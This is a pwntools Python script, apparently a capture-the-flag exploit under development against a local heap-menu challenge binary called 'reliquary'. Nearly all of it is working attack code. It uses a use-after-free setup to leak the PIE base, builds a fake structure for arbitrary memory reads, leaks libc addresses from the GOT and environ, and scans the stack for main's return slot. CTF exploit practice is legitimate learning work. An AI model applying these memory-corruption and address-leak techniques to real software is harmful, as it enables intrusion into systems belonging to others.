from pwn import *
context.log_level='error'
context.arch='amd64'
LD='/home/thinh/ctf/bypassctf/scratch/92/testenv/ld-linux-x86-64.so.2'
LIBDIR='/home/thinh/ctf/bypassctf/scratch/92/testenv'
BIN='/home/thinh/ctf/bypassctf/scratch/92/testenv/reliquary'
MENU=b'\n[1]forge [2]inspect [3]reforge [4]discard [5]leave\n> '
libc_elf=ELF('/home/thinh/ctf/bypassctf/scratch/92/reliquary/libc.so.6')
p=process([LD,'--library-path',LIBDIR,BIN])
def menu(): p.recvuntil(MENU)
def inspect_raw(i,L):
    p.send(b'2\n'); p.recvuntil(b'which: '); p.send(f'{i}\n'.encode()); d=p.recvn(L); p.recvn(1); menu(); return d
def reforge_raw(i,data):
    p.send(b'3\n'); p.recvuntil(b'which: '); p.send(f'{i}\n'.encode()); p.recvuntil(b'new bytes: '); p.send(data); p.recvuntil(b'reforged\n'); menu()
menu()
# setup relic0/1
p.send(b'1\n'); p.recvuntil(b'length (max 48): '); p.send(b'48\n'); p.recvuntil(b'relic bytes: '); p.send(b'A'*48); p.recvuntil(b'forged relic #0\n'); menu()
p.send(b'4\n'); p.recvuntil(b'which: '); p.send(b'0\n'); p.recvuntil(b'discarded\n'); menu()
p.send(b'1\n'); p.recvuntil(b'length (max 48): '); p.send(b'48\n'); p.recvuntil(b'relic bytes: '); p.send(b'B'); p.recvuntil(b'forged relic #1\n'); menu()
leak=inspect_raw(0,48)
s0=u64(leak[0x10:0x18]); pie=s0-0x40e0
def set_fake(L,P): reforge_raw(1, p64(0)+p64(L)+p64(P)+p64(0)*3)
def arb_read(P,L): set_fake(L,P); return inspect_raw(0,L)
wgot=arb_read(pie+0x3f90,8); libc_base=u64(wgot)-libc_elf.symbols['write']
env=u64(arb_read(libc_base+libc_elf.symbols['environ'],8))
print('pie',hex(pie),'libc',hex(libc_base),'env',hex(env))
target=libc_base+0x29d90
# scan a page-aligned range around environ
base=(env-0x4000)&~0xfff
hits=[]
for off in range(0, 0x6000, 0x1000):
    addr=base+off
    try:
        d=arb_read(addr,0x1000)
    except Exception as e:
        print('read fail',hex(addr),e); continue
    for i in range(0,0x1000-8,8):
        if u64(d[i:i+8])==target:
            hits.append(addr+i)
print('hits for main ret slot:', [hex(x) for x in hits])
print('env-0x4000..:', (env-base))
# verify via gdb? print /proc maps stack
maps=open(f'/proc/{p.pid}/maps').read()
for l in maps.splitlines():
    if '[stack]' in l: print('STACKMAP',l)
p.close()
